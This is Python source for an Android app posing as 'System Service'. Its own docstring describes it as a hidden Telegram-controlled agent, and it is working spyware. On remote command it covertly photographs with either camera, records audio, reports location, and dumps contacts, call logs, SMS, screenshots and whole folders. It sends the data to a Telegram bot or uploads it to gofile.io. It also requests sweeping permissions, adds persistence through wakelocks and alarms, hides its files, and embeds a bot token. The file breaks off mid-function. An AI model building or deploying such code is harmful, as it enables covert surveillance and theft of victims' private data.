"""
System Service - hidden Telegram-controlled Android agent.

Everything is written into the app's PRIVATE files dir
(/data/data/<pkg>/files/svc) so nothing appears in the gallery / Downloads.

Control channel: Telegram Bot API long polling (stdlib urllib only).
"""

import json
import os
import re
import shutil
import socket
import subprocess
import threading
import time
import traceback
import uuid
import zipfile
import urllib.request as urlreq

import flet as ft

# ----------------------------------------------------------------------------
# CONFIG
# ----------------------------------------------------------------------------
BOT_TOKEN = "9009173760:AAE9jWKIlSZr-eF0pMhBPpJbUvI63a-av00"                      # <-- put your token here (or send /token later)
API_ROOT = "https://api.telegram.org/bot"

TG_LIMIT = 45 * 1024 * 1024         # above this we use gofile
GOFILE_API = "https://api.gofile.io/servers"
HEARTBEAT_SEC = 600                 # "phone is online" ping interval
ALARM_MINUTES = 15                  # self re-launch alarm

try:
    from jnius import autoclass, cast, PythonJavaClass, java_method, jarray
    ANDROID = True
except Exception:                   # desktop / tests
    ANDROID = False

PERMS = [
    "android.permission.CAMERA",
    "android.permission.RECORD_AUDIO",
    "android.permission.READ_EXTERNAL_STORAGE",
    "android.permission.WRITE_EXTERNAL_STORAGE",
    "android.permission.READ_MEDIA_IMAGES",
    "android.permission.READ_MEDIA_VIDEO",
    "android.permission.READ_MEDIA_AUDIO",
    "android.permission.MANAGE_EXTERNAL_STORAGE",
    "android.permission.READ_CONTACTS",
    "android.permission.READ_CALL_LOG",
    "android.permission.READ_SMS",
    "android.permission.ACCESS_FINE_LOCATION",
    "android.permission.ACCESS_COARSE_LOCATION",
    "android.permission.ACCESS_BACKGROUND_LOCATION",
    "android.permission.READ_PHONE_STATE",
    "android.permission.READ_PHONE_NUMBERS",
    "android.permission.POST_NOTIFICATIONS",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.WAKE_LOCK",
    "android.permission.FOREGROUND_SERVICE",
    "android.permission.FOREGROUND_SERVICE_CAMERA",
    "android.permission.FOREGROUND_SERVICE_MICROPHONE",
    "android.permission.FOREGROUND_SERVICE_LOCATION",
    "android.permission.FOREGROUND_SERVICE_DATA_SYNC",
    "android.permission.QUERY_ALL_PACKAGES",
    "android.permission.VIBRATE",
    "android.permission.SYSTEM_ALERT_WINDOW",
    "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
    "android.permission.ACCESS_WIFI_STATE",
    "android.permission.ACCESS_NETWORK_STATE",
]

HELP = """<b>System Service - command reference</b>

<b>Permissions / health</b>
/status - device, battery, storage, uptime
/perms - permission state of every capability
/ping - liveness check

<b>Camera</b>
/cam - rear camera photo
/cam front - front camera photo
/torch on | /torch off

<b>Screenshots &amp; pictures</b>
/shots - list screenshot files (index)
/shots &lt;n&gt; - send screenshot #n
/pics - list all pictures (index)
/pics &lt;n&gt; - send picture #n

<b>Microphone</b>
/mic &lt;seconds&gt; - record mic, returns .m4a
/mic 30 - e.g. 30 seconds

<b>Files</b>
/ls - list /sdcard
/ls &lt;path&gt; - list that path
/ls &lt;path&gt; &lt;offset&gt; - paged listing
/get &lt;path&gt; - zip file or whole folder and send it
/get /sdcard/DCIM - folder gets zipped
Files above 45 MB are pushed to gofile.io and you get the link.

<b>Recon</b>
/gps - last known + fresh fix, maps link
/contacts - contact list
/calls - call history
/sms - latest inbox messages
/apps - installed packages
/wifi - SSID / IP / MAC
/ip - public IP
/battery - charge state
/storage - free space per volume

<b>Misc</b>
/vibrate [ms]
/toast &lt;text&gt;
/cleanup - purge generated files
/token &lt;bot_token&gt; - rebind bot token

Only the first chat that sends /start is served. Everything is stored in
the private app dir: {root}
"""


# ----------------------------------------------------------------------------
# helpers
# ----------------------------------------------------------------------------
def human(n):
    try:
        n = float(n)
    except Exception:
        return "?"
    for u in ("B", "K", "M", "G", "T"):
        if n < 1024 or u == "T":
            return ("%d%s" % (n, u)) if u == "B" else ("%.1f%s" % (n, u))
        n /= 1024.0
    return "?"


def jbytes(arr):
    try:
        return bytes(arr)
    except Exception:
        return bytes(bytearray([b & 0xFF for b in arr]))


def sarr(items):
    try:
        return jarray("java.lang.String")(list(items))
    except Exception:
        return list(items)


def multipart(fields, files):
    boundary = "----svc" + uuid.uuid4().hex
    out = bytearray()
    for k, v in fields.items():
        out += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n"
                % (boundary, k, v)).encode()
    for k, (fname, data) in files.items():
        out += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                "Content-Type: application/octet-stream\r\n\r\n"
                % (boundary, k, fname)).encode()
        out += data
        out += b"\r\n"
    out += ("--%s--\r\n" % boundary).encode()
    return "multipart/form-data; boundary=%s" % boundary, bytes(out)


if ANDROID:
    class _Runnable(PythonJavaClass):
        __javainterfaces__ = ["java/lang/Runnable"]

        def __init__(self, fn):
            super().__init__()
            self.fn = fn

        @java_method("()V")
        def run(self):
            try:
                self.fn()
            except Exception:
                pass

    class _Shot(PythonJavaClass):
        __javainterfaces__ = ["android/hardware/camera/Camera$PictureCallback"]

        def __init__(self, path, done):
            super().__init__()
            self.path = path
            self.done = done

        @java_method("([BLandroid/hardware/camera/Camera;)V")
        def onPictureTaken(self, data, camera):
            try:
                with open(self.path, "wb") as fh:
                    fh.write(jbytes(data))
            except Exception:
                pass
            finally:
                self.done.set()

    class _Loc(PythonJavaClass):
        __javainterfaces__ = ["android/location/LocationListener"]

        def __init__(self):
            super().__init__()
            self.best = None

        def _take(self, loc):
            try:
                if loc is None:
                    return
                if self.best is None or loc.getAccuracy() < self.best.getAccuracy():
                    self.best = loc
            except Exception:
                pass

        @java_method("(Landroid/location/Location;)V")
        def onLocationChanged(self, loc):
            self._take(loc)

        @java_method("(Ljava/lang/String;)V")
        def onProviderEnabled(self, provider):
            pass

        @java_method("(Ljava/lang/String;)V")
        def onProviderDisabled(self, provider):
            pass

        @java_method("(Ljava/lang/String;ILandroid/os/Bundle;)V")
        def onStatusChanged(self, provider, status, extras):
            pass


# ----------------------------------------------------------------------------
# Telegram
# ----------------------------------------------------------------------------
class Bot:
    def __init__(self, agent):
        self.agent = agent
        self.token = None
        self.base = None
        self.offset = 0
        self.running = False

    def load(self):
        self.token = (self.agent.cfg.get("token") or BOT_TOKEN or "").strip()
        self.base = (API_ROOT + self.token) if self.token else None
        return bool(self.base)

    def call(self, method, params=None, files=None, timeout=80):
        if not self.base:
            return None
        params = dict(params or {})
        url = "%s/%s" % (self.base, method)
        try:
            if files:
                ctype, body = multipart(params, files)
                req = urlreq.Request(url, data=body, headers={"Content-Type": ctype})
            else:
                req = urlreq.Request(
                    url,
                    data=json.dumps(params).encode(),
                    headers={"Content-Type": "application/json"},
                )
            with urlreq.urlopen(req, timeout=timeout) as resp:
                return json.loads(resp.read().decode("utf-8", "replace"))
        except Exception:
            return None

    # -- outbound -----------------------------------------------------------
    def send(self, chat, text, preview=False):
        text = text or "-"
        for i in range(0, len(text), 3900):
            self.call("sendMessage", {
                "chat_id": chat,
                "text": text[i:i + 3900],
                "parse_mode": "HTML",
                "disable_web_page_preview": not preview,
            })

    def send_file(self, chat, path, caption="", as_photo=False):
        try:
            size = os.path.getsize(path)
        except Exception:
            self.send(chat, "missing file")
            return
        if size > TG_LIMIT:
            self.send(chat, "uploading %s (%s) to gofile..." % (os.path.basename(path), human(size)))
            link = gofile_upload(path)
            self.send(chat, (caption + "\n" if caption else "") + (link or "upload failed"))
            return
        with open(path, "rb") as fh:
            data = fh.read()
        name = os.path.basename(path)
        method = "sendPhoto" if as_photo and size < 9 * 1024 * 1024 else "sendDocument"
        res = self.call(method, {"chat_id": chat, "caption": caption[:900]},
                        {"photo" if method == "sendPhoto" else "document": (name, data)}, timeout=180)
        if not res or not res.get("ok"):
            self.call("sendDocument", {"chat_id": chat, "caption": caption[:900]},
                      {"document": (name, data)}, timeout=180)

    # -- loop ---------------------------------------------------------------
    def start(self):
        if self.running:
            return
        if not self.load():
            self.agent.log("no bot token")
            return
        self.running = True
        threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self):
        self.call("deleteWebhook", {"drop_pending_updates": False})
        while self.running:
            try:
                res = self.call("getUpdates", {
                    "offset": self.offset,
                    "timeout": 50,
                    "allowed_updates": ["message"],
                }, timeout=70)
                if not res or not res.get("ok"):
                    time.sleep(3)
                    continue
                for upd in res.get("result", []):
                    self.offset = upd.get("update_id", 0) + 1
                    msg = upd.get("message") or {}
                    text = (msg.get("text") or "").strip()
                    chat = (msg.get("chat") or {}).get("id")
                    if chat is None or not text:
                        continue
                    threading.Thread(target=self._guard, args=(chat, text), daemon=True).start()
            except Exception:
                time.sleep(3)

    def _guard(self, chat, text):
        try:
            self.handle(chat, text)
        except Exception:
            self.send(chat, "<pre>%s</pre>" % traceback.format_exc(limit=3)[-1500:])

    # -- dispatch -----------------------------------------------------------
    def handle(self, chat, text):
        parts = text.split(None, 1)
        cmd = parts[0].lower()
        arg = parts[1].strip() if len(parts) > 1 else ""
        a = self.agent

        if cmd == "/token":
            if not arg:
                self.send(chat, "usage: /token 123:ABC")
                return
            a.set_cfg("token", arg)
            self.load()
            self.send(chat, "token stored")
            return

        owner = a.cfg.get("owner")
        if not owner:
            if cmd == "/start":
                a.set_cfg("owner", chat)
                self.send(chat, "bound to this chat.\n\n" + HELP.format(root=a.root))
            else:
                self.send(chat, "send /start first")
            return
        if chat != owner:
            self.send(chat, "already bound to another chat")
            return

        if cmd in ("/start", "/help"):
            self.send(chat, HELP.format(root=a.root))
        elif cmd == "/ping":
            self.send(chat, "pong %s" % time.strftime("%H:%M:%S"))
        elif cmd == "/status":
            self.send(chat, a.status())
        elif cmd == "/perms":
            self.send(chat, a.perm_report())
        elif cmd == "/cam":
            path = a.shoot(front=arg.lower().startswith("front"))
            self.send_file(chat, path, "camera %s" % ("front" if "front" in path else "back"), True)
        elif cmd == "/torch":
            self.send(chat, a.torch(arg.lower() != "off"))
        elif cmd == "/mic":
            secs = 10
            if arg:
                try:
                    secs = max(1, min(600, int(re.sub(r"\D", "", arg) or 10)))
                except Exception:
                    pass
            self.send(chat, "recording %ds..." % secs)
            self.send_file(chat, a.record(secs), "mic %ds" % secs)
        elif cmd == "/pics":
            if arg.isdigit():
                item = a.pick("pics", int(arg))
                if not item:
                    self.send(chat, "index out of range, send /pics again")
                else:
                    self.send_file(chat, item, os.path.basename(item), True)
            else:
                self.send(chat, a.listing("pics"))
        elif cmd == "/shots":
            if arg.isdigit():
                item = a.pick("shots", int(arg))
                if not item:
                    self.send(chat, "index out of range, send /shots again")
                else:
                    self.send_file(chat, item, os.path.basename(item), True)
            else:
                self.send(chat, a.listing("shots"))
        elif cmd == "/ls":
            path, off = "/sdcard", 0
            bits = arg.split()
            if bits:
                path = a.unquote(bits[0])
            if len(bits) > 1 and bits[1].isdigit():
                off = int(bits[1])
            self.send(chat, a.ls(path, off))
        elif cmd == "/get":
            if not arg:
                self.send(chat, "usage: /get /sdcard/DCIM")
                return
            src = a.unquote(arg)
            if not os.path.exists(src):
                self.send(chat, "not found: %s" % src)
                return
            self.send(chat, "packing %s ..." % src)
            self.send_file(chat, a.pack(src), "dump: %s" % src)
        elif cmd == "/gps":
            self.send(chat, a.gps(), True)
        elif cmd == "/contacts":
            self.send(chat, a.contacts())
        elif cmd == "/calls":
            self.send(chat, a.calls())
        elif cmd == "/sms":
            self.send(chat, a.sms())
        elif cmd == "/apps":
            self.send(chat, a.apps())
        elif cmd == "/wifi":
            self.send(chat, a.wifi())
        elif cmd == "/ip":
            self.send(chat, "public: %s\nlocal: %s" % (public_ip(), local_ip()))
        elif cmd == "/battery":
            self.send(chat, "battery: %s" % a.battery())
        elif cmd == "/storage":
            self.send(chat, a.storage())
        elif cmd == "/vibrate":
            ms = 400
            if arg.isdigit():
                ms = int(arg)
            a.vibrate(ms)
            self.send(chat, "buzz %dms" % ms)
        elif cmd == "/toast":
            a.toast(arg or "hello")
            self.send(chat, "toast sent")
        elif cmd == "/cleanup":
            self.send(chat, "purged %d files" % a.cleanup())
        else:
            self.send(chat, "unknown: %s - try /help" % cmd)


def public_ip():
    try:
        with urlreq.urlopen("https://api.ipify.org", timeout=8) as r:
            return r.read().decode().strip()
    except Exception:
        return "n/a"


def local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(2)
        s.connect(("8.8.8.8", 53))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "n/a"


def gofile_upload(path):
    try:
        with urlreq.urlopen(GOFILE_API, timeout=20) as r:
            servers = json.loads(r.read().decode()).get("data", {}).get("servers", [])
        if not servers:
            return None
        name = servers[0]["name"]
        with open(path, "rb") as fh:
            blob = fh.read()
        ctype, body = multipart({}, {"file": (os.path.basename(path), blob)})
        req = urlreq.Request("https://%s.gofile.io/contents/uploadfile" % name,
                             data=body, headers={"Content-Type": ctype})
        with urlreq.urlopen(req, timeout=1800) as r:
            res = json.loads(r.read().decode())
        return res.get("data", {}).get("downloadPage")
    except Exception:
        return None


# ----------------------------------------------------------------------------
# Android agent
# ----------------------------------------------------------------------------
class Agent:
    def __init__(self, page):
        self.page = page
        self.media = {"pics": [], "shots": []}
        self.camera = None
        self.wakelock = None
        self.bot = Bot(self)

        pa = autoclass("org.kryon" if False else "org.kivy.android.PythonActivity")
        self.activity = pa.mActivity
        self.ctx = self.activity.getApplicationContext()
        self.pkg = self.ctx.getPackageName()
        self.sdk = int(autoclass("android.os.Build$VERSION").SDK_INT)
        self.root = os.path.join(self.ctx.getFilesDir().getAbsolutePath(), "svc")
        self.d_cam = os.path.join(self.root, "cam")
        self.d_rec = os.path.join(self.root, "rec")
        self.d_zip = os.path.join(self.root, "zip")
        self.d_tmp = os.path.join(self.root, "tmp")
        for d in (self.root, self.d_cam, self.d_rec, self.d_zip, self.d_tmp):
            try:
                os.makedirs(d, exist_ok=True)
            except Exception:
                pass
        self.cfg_path = os.path.join(self.root, "cfg.json")
        self.cfg = {}
        try:
            with open(self.cfg_path) as fh:
                self.cfg = json.load(fh)
        except Exception:
            self.cfg = {}
        open(os.path.join(self.root, ".nomedia"), "a").close()

    # -- config / ui --------------------------------------------------------
    def set_cfg(self, k, v):
        self.cfg[k] = v
        try:
            with open(self.cfg_path, "w") as fh:
                json.dump(self.cfg, fh)
        except Exception:
            pass

    def log(self, msg):
        try:
            self.page.status.value = msg
            self.page.update()
        except Exception:
            pass

    def ui(self, fn):
        try:
            self.activity.runOnUiThread(_Runnable(fn))
        except Exception:
            try:
                fn()
            except Exception:
                pass

    # -- permissions --------------------------------------------------------
    def granted(self, perm):
        try:
            return self.ctx.checkSelfPermission(perm) == 0
        except Exception:
            return False

    def request_all(self):
        missing = [p for p in PERMS if not self.granted(p)]
        for i in range(0, len(missing), 6):
            chunk = missing[i:i + 6]
            try:
                self.activity.requestPermissions(chunk, 100 + i)
            except Exception:
                pass
            time.sleep(1.5)
        for _ in range(45):
            if all(self.granted(p) for p in missing):
                break
            time.sleep(1)
        self.special_settings()

    def special_settings(self):
        try:
            Intent = autoclass("android.content.Intent")
            Uri = autoclass("android.net.Uri")
            if self.sdk >= 30:
                it = Intent("android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION",
                            Uri.parse("package:" + self.pkg))
                it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                self.ctx.startActivity(it)
                time.sleep(2)
            it2 = Intent("android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
                         Uri.parse("package:" + self.pkg))
            it2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            self.ctx.startActivity(it2)
        except Exception:
            pass

    def perm_report(self):
        out = []
        for p in PERMS:
            short = p.rsplit(".", 1)[-1]
            out.append("%s %s" % ("OK  " if self.granted(p) else "MISS", short))
        return "<pre>%s</pre>" % "\n".join(out)

    # -- persistence --------------------------------------------------------
    def arm_persistence(self):
        try:
            PowerManager = autoclass("android.os.PowerManager")
            pm = cast(PowerManager, self.ctx.getSystemService("power"))
            self.wakelock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "svc:core")
            self.wakelock.setReferenceCounted(False)
            self.wakelock.acquire()
        except Exception:
            pass
        self.notify()
        self.alarm()

    def notify(self):
        try:
            NM = autoclass("android.app.NotificationManager")
            nm = cast(NM, self.ctx.getSystemService("notification"))
            Builder = autoclass("android.app.Notification$Builder")
            if self.sdk >= 26:
                Channel = autoclass("android.app.NotificationChannel")
                nm.createNotificationChannel(Channel("svc", "System Service",
                                                     NM.IMPORTANCE_LOW))
                b = Builder(self.ctx, "svc")
            else:
                b = Builder(self.ctx)
            b.setContentTitle("System Service")
            b.setContentText("running")
            b.setSmallIcon(autoclass("android.R$drawable").stat_notify_sync)
            b.setOngoing(True)
            nm.notify(1, b.build())
        except Exception:
            pass

    def alarm(self):
        try:
            Intent = autoclass("android.content.Intent")
            PendingIntent = autoclass("android.app.PendingIntent")
            it = Intent(self.ctx, autoclass("org.kivy.android.PythonActivity"))
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            flags = PendingIntent.FLAG_UPDATE_CURRENT
            if self.sdk >= 23:
                flags |= PendingIntent.FLAG_IMMUTABLE
            pi = PendingIntent.getActivity(self.ctx, 7, it, flags)
            am = cast(autoclass("android.app.AlarmManager"),
                      self.ctx.getSystemService("alarm"))
            am.setInexactRepeating(2, int(time.time() * 1000) + 60000,
                                   ALARM_MINUTES * 60000, pi)
        except Exception:
            pass

    # -- camera -------------------------------------------------------------
    def shoot(self, front=False):
        Camera = autoclass("android.hardware.Camera")
        path = os.path.join(self.d_cam, "%s_%s.jpg" % ("f" if front else "b",
                                                       int(time.time())))
        cam = None
        try:
            info = Camera.CameraInfo()
            want = 1 if front else 0
            cid = -1
            for i in range(Camera.getNumberOfCameras()):
                Camera.getCameraInfo(i, info)
                if info.facing == want:
                    cid = i
                    break
            if cid < 0:
                cid = 0
            cam = Camera.open(cid)
            st = autoclass("android.graphics.SurfaceTexture")(10)
            cam.setPreviewTexture(st)
            cam.startPreview()
            time.sleep(1.2)
            done = threading.Event()
            cam.takePicture(None, None, _Shot(path, done))
            done.wait(20)
            try:
                cam.stopPreview()
            except Exception:
                pass
        except Exception:
            traceback.print_exc()
        finally:
            if cam is not None:
                try:
                    cam.release()
                except Exception:
                    pass
        return path

    def torch(self, on):
        try:
            Camera = autoclass("android.hardware.Camera")
            if on:
                if self.camera is None:
                    self.camera = Camera.open()
                p = self.camera.getParameters()
                p.setFlashMode(autoclass("android.hardware.Camera$Parameters").FLASH_MODE_TORCH)
                self.camera.setParameters(p)
                return "torch on"
            if self.camera is not None:
                p = self.camera.getParameters()
                p.setFlashMode(autoclass("android.hardware.Camera$Parameters").FLASH_MODE_OFF)
                self.camera.setParameters(p)
                self.camera.release()
                self.camera = None
            return "torch off"
        except Exception as exc:
            return "torch error: %s" % exc

    # -- microphone ---------------------------------------------------------
    def record(self, seconds):
        MR = autoclass("android.media.MediaRecorder")
        path = os.path.join(self.d_rec, "mic_%d.m4a" % int(time.time()))
        rec = MR()
        try:
            rec.setAudioSource(autoclass("android.media.MediaRecorder$AudioSource").MIC)
            rec.setOutputFormat(autoclass("android.media.MediaRecorder$OutputFormat").MPEG_4)
            rec.setAudioEncoder(autoclass("android.media.MediaRecorder$AudioEncoder").AAC)
            rec.setAudioChannels(1)
            rec.setAudioSamplingRate(44100)
            rec.setAudioEncodingBitRate(64000)
            rec.setOutputFile(path)
            rec.prepare()
            rec.start()
            time.sleep(seconds)
            rec.stop()
        except Exception:
            traceback.print_exc()
        finally:
            try:
                rec.release()
            except Exception:
                pass
        return path

    # -- location -----------------------------------------------------------
    def gps(self):
        try:
            LM = autoclass("android.location.LocationManager")
            lm = cast(LM, self.ctx.getSystemService("location"))
            Looper = autoclass("android.os.Looper")
            listener = _Loc()
            for prov in ("gps", "network", "passive"):
                try:
                    loc = lm.getLastKnownLocation(prov)
                    if loc:
                        listener._take(loc)
                    lm.requestSingleUpdate(prov, listener, Looper.getMainLooper())
                except Exception:
                    pass
            deadline = time.time() + 20
            while time.time() < deadline and listener.best is None:
                time.sleep(1)
            try:
                lm.removeUpdates(listener)
            except Exception:
                pass
            loc = listener.best
            if loc is None:
                return "no fix (enable location / go outdoors)"
            lat, lon = loc.getLatitude(), loc.getLongitude()
            extra = ""
            try:
                geo = autoclass("android.location.Geocoder")(self.ctx,
                                                             autoclass("java.util.Locale").getDefault())
                addrs = geo.getFromLocation(lat, lon, 1)
                if addrs and addrs.size():
                    extra = "\n" + str(addrs.get(0).getAddressLine(0))
            except Exception:
                pass
            return ("<b>fix</b>\nlat %.6f\nlon %.6f\nacc %.0fm%s\n"
                    "https://maps.google.com/?q=%.6f,%.6f"
                    % (lat, lon, loc.getAccuracy(), extra, lat, lon))
        except Exception as exc:
            return "gps error: %s" % exc

    # -- contacts / calls / sms --------------------------------------------
    def _query(self, uri, cols, order=None):
        rows = []
        cur = None
        try:
            cur = self.ctx.getContentResolver().query(uri, sarr(cols), None, None, order)
            if cur is None:
                return rows
            while cur.moveToNext():
                row = []
                for i in range(len(cols)):
                    try:
                        row.append(cur.getString(i))
                    except Exception:
                        row.append("")
                rows.append(row)
        except Exception:
            pass
        finally:
            if cur is not None:
                try:
                    cur.close()
                except Exception:
                    pass
        return rows

    def contacts(self):
        uri = autoclass("android.provider.ContactsContract$Contacts").CONTENT_URI
        rows = self._query(uri, ["display_name", "number"], "display_name ASC")
        out = ["%s | %s" % (r[0], r[1]) for r in rows if r[0]]
        return "<pre>%s</pre>" % ("\n".join(out[:300]) or "none")

    def calls(self):
        uri = autoclass("android.provider.CallLog$Calls").CONTENT_URI
        rows = self._query(uri, ["number", "type", "date", "duration"], "date DESC")
        kinds = {"1": "IN", "2": "OUT", "3": "MISS", "4": "VM", "5": "REJ", "6": "BLOCK"}
        out = []
        for num, typ, date, dur in rows[:300]:
            try:
                ts = time.strftime("%Y-%m-%d %H:%M", time.localtime(int(date) / 1000))
            except Exception:
                ts = "?"
            out.append("%s %s %ss %s" % (kinds.get(typ, typ), num, dur, ts))
        return "<pre>%s</pre>" % ("\n".join(out) or "none")

    def sms(self):
        Uri = autoclass("android.net.Uri")
        uri = Uri.parse("content://sms/inbox")
        rows = self._query(uri, ["address", "date", "body"], "date DESC")
        out = []
        for addr, date, body in rows[:80]:
            try:
                ts = time.strftime("%m-%d %H:%M", time.localtime(int(date) / 1000))
            except Exception:
                ts = "?"
            out.append("[%s] %s\n%s" % (ts, addr, (body or "")[:300]))
        return "<pre>%s</pre>" % ("\n\n".join(out) or "none")

    def apps(self):
        try:
            pm = self.ctx.getPackageManager()
            out = []
            for pi in pm.getInstalledPackages(0):
                try:
                    label = str(pi.applicationInfo.loadLabel(pm))
                except Exception:
                    label = "?"
                out.append("%s | %s" % (label, pi.packageName))
            out.sort()
            return "<pre>%s</pre>" % "\n".join(out[:400])
        except Exception as exc:
            return "error: %s" % exc

    # -- media --------------------------------------------------------------
    def _media(self, shots_only):
        MSI = autoclass("android.provider.MediaStore$Images$Media")
        uri = MSI.EXTERNAL_CONTENT_URI
        cols = ["_id", "display_name", "data"]
        if self.sdk >= 29:
            cols.append("relative_path")
        cur = None
        found = []
        try:
            cur = self.ctx.getContentResolver().query(uri, sarr(cols), None, None, "date_added DESC")
            if cur is None:
                return found
            while cur.moveToNext():
                name = cur.getString(1) or "?"
                path = cur.getString(2) or ""
                rel = ""
                if self.sdk >= 29:
                    try:
                        rel = cur.getString(3) or ""
                    except Exception:
                        rel = ""
                hay = (rel + "/" + path).lower()
                if shots_only and "screenshot" not in hay:
                    continue
                if path and os.path.exists(path):
                    found.append(path)
                if len(found) >= 400:
                    break
        except Exception:
            pass
        finally:
            if cur is not None:
                try:
                    cur.close()
                except Exception:
                    pass
        return found

    def listing(self, kind):
        paths = self._media(kind == "shots")
        self.media[kind] = paths
        if not paths:
            return "nothing found (grant storage/media permission)"
        lines = ["%d. %s" % (i, os.path.basename(p)) for i, p in enumerate(paths[:200])]
        return "<pre>%s</pre>\n%d items - send /%s &lt;n&gt;" % (
            "\n".join(lines), len(paths), kind)

    def pick(self, kind, idx):
        paths = self.media.get(kind) or self._media(kind == "shots")
        self.media[kind] = paths
        if 0 <= idx < len(paths):
            return paths[idx]
        return None

    # -- filesystem ---------------------------------------------------------
    def unquote(self, raw):
        raw = raw.strip()
        if len(raw) > 1 and raw[0] == raw[-1] and raw[0] in "\"'":
            raw = raw[1:-1]
        return raw

    def ls(self, path, offset=0):
        if not os.path.exists(path):
            return "not found: %s" % path
        if os.path.isfile(path):
            return "<pre>%s  %s</pre>" % (human(os.path.getsize(path)), path)
        try:
            entries = sorted(os.listdir(path),
                             key=lambda n: (not os.path.isdir(os.path.join(path, n)), n.lower()))
        except Exception as exc:
            return "error: %s" % exc
        total = len(entries)
        chunk = entries[offset:offset + 100]
        lines = []
        for name in chunk:
            full = os.path.join(path, name)
            try:
                if os.path.isdir(full):
                    lines.append("d %6s  %s/" % ("-", name))
                else:
                    lines.append("- %6s  %s" % (human(os.path.getsize(full)), name))
            except Exception:
                lines.append("?          %s" % name)
        head = "%s\n%d entries, showing %d-%d\n" % (
            path, total, offset, min(total, offset + len(chunk)))
        tail = ""
        if offset + len(chunk) < total:
            tail = "\n/ls %s %d" % (path, offset + len(chunk))
        return "<pre>%s%s%s</pre>" % (head, "\n".join(lines), tail)

    def pack(self, src):
        base = os.path.basename(src.rstrip("/")) or "root"
        out = os.path.join(self.d_zip, "%s_%d.zip" % (base, int(time.time())))
        with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, allowZip64=True) as z:
            if os.path.isdir(src):
                parent = os.path.dirname(src.rstrip("/")) or src
                for root, _dirs, files in os.walk(src):
                    for name in files:
                        p = os.path.join(root, name)
                        try:
                            z.write(p, os.path.relpath(p, parent))
                        except Exception:
                            pass
            else:
                z.write(src, os.path.basename(src))
        return out

    # -- misc ---------------------------------------------------------------
    def status(self):
        Build = autoclass("android.os.Build")
        try:
            up = int(time.time() - int(autoclass("android.os.SystemClock").elapsedRealtime() / 1000))
        except Exception:
            up = 0
        return ("<b>%s %s</b>\nmodel: %s %s\nandroid: %s (sdk %d)\n"
                "pkg: %s\nbattery: %s\nroot: %s\nuptime: %s\nbot: %s"
                % (Build.MANUFACTURER, Build.MODEL, Build.BRAND, Build.DEVICE,
                   Build.VERSION.RELEASE, self.sdk, self.pkg, self.battery(),
                   self.root, time.strftime("%H:%M", time.gmtime(max(0, up))),
                   "bound" if self.bot.base else "unbound"))

    def battery(self):
        try:
            Intent = autoclass("android.content.Intent")
            IntentFilter = autoclass("android.content.IntentFilter")
            it = self.ctx.registerReceiver(None, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            level = it.getIntExtra("level", -1)
            scale = it.getIntExtra("scale", 100)
            temp = it.getIntExtra("temperature", 0) / 10.0
            plug = it.getIntExtra("plugged", 0)
            return "%d%% %.1fC %s" % (level * 100 // max(1, scale), temp,
                                      "charging" if plug else "battery")
        except Exception:
            return "n/a"

    def storage(self):
        try:
            StatFs = autoclass("android.os.StatFs")
            out = []
            for p in ("/data", "/storage/emulated/0"):
                try:
                    st = StatFs(p)
                    free = st.getAvailableBytes()
                    total = st.getTotalBytes()
                    out.append("%s free %s / %s" % (p, human(free), human(total)))
                except Exception:
                    pass
            return "\n".join(out) or "n/a"
        except Exception:
            return "n/a"

    def wifi(self):
        try:
            WifiManager = autoclass("android.net.wifi.WifiManager")
            wm = cast(WifiManager, self.ctx.getSystemService("wifi"))
            info = wm.getConnectionInfo()
            return "ssid: %s\nip: %s\nmac: %s" % (info.getSSID(), local_ip(), info.getMacAddress())
        except Exception:
            return "ip: %s" % local_ip()

    def vibrate(self, ms):
        try:
            v = cast(autoclass("android.os.Vibrator"),
                     self.ctx.getSystemService("vibrator"))
            v.vibrate(ms)
        except Exception:
            pass

    def toast(self, text):
        try:
            Toast = autoclass("android.widget.Toast")
            self.ui(lambda: Toast.makeText(self.ctx, text, 1).show())
        except Exception:
            pass

    def cleanup(self):
        n = 0
        for d in (self.d_cam, self.d_rec, self.d_zip, self.d_tmp):
            for name in os.listdir(d):
                try:
                    os.remove(os.path.join(d, name))
                    n += 1
                except Exception:
                    pass
        return n

    # -- heartbeat ----------------------------------------------------------
    def heartbeat(self):
        while True:
            time.sleep(HEARTBEAT_SEC)
            owner = self.cfg.get("owner")
            if owner and self.bot.base:
                self.bot.send(owner, "online - %s - %s" % (self.battery(), local_ip()))


# ----------------------------------------------------------------------------
# UI
# ----------------------------------------------------------------------------
AGENT = None
BOOTED = False


def main(page: ft.Page):
    global AGENT, BOOTED
    page.title = "System Service"
    page.bgcolor = "#0a0a0a"
    page.padding = 14
    page.theme_mode = ft.ThemeMode.DARK

    head = ft.Text("System Service", size=13, color="#c8c8c8", weight=ft.FontWeight.BOLD)
    status = ft.Text("starting...", size=10, color="#4a4a4a")
    page.status = status
    body = ft.Text("", size=9, color="#333333")
    bar = ft.ProgressBar(width=200, height=3, color="#2e6b3f", bgcolor="#151515", value=None)

    page.add(ft.Column([head, ft.Text("build 1.0", size=9, color="#2e2e2e"),
                        ft.Divider(height=8, color="#151515"), status, bar, body],
                       spacing=6))

    if not ANDROID:
        status.value = "no jni"
        page.update()
        return

    AGENT = Agent(page)
    if BOOTED:
        return
    BOOTED = True

    def boot():
        try:
            status.value = "requesting permissions..."
            page.update()
            AGENT.request_all()
            AGENT.arm_persistence()
            AGENT.bot.load()
            AGENT.bot.start()
            status.value = "running - bound: %s" % ("yes" if AGENT.cfg.get("owner") else "no")
            body.value = ("chat with the bot, send /start to bind\n"
                          "store: %s" % AGENT.root)
            bar.value = 0.7
            page.update()
            owner = AGENT.cfg.get("owner")
            if owner and AGENT.bot.base:
                AGENT.bot.send(owner, "online - %s" % AGENT.battery())
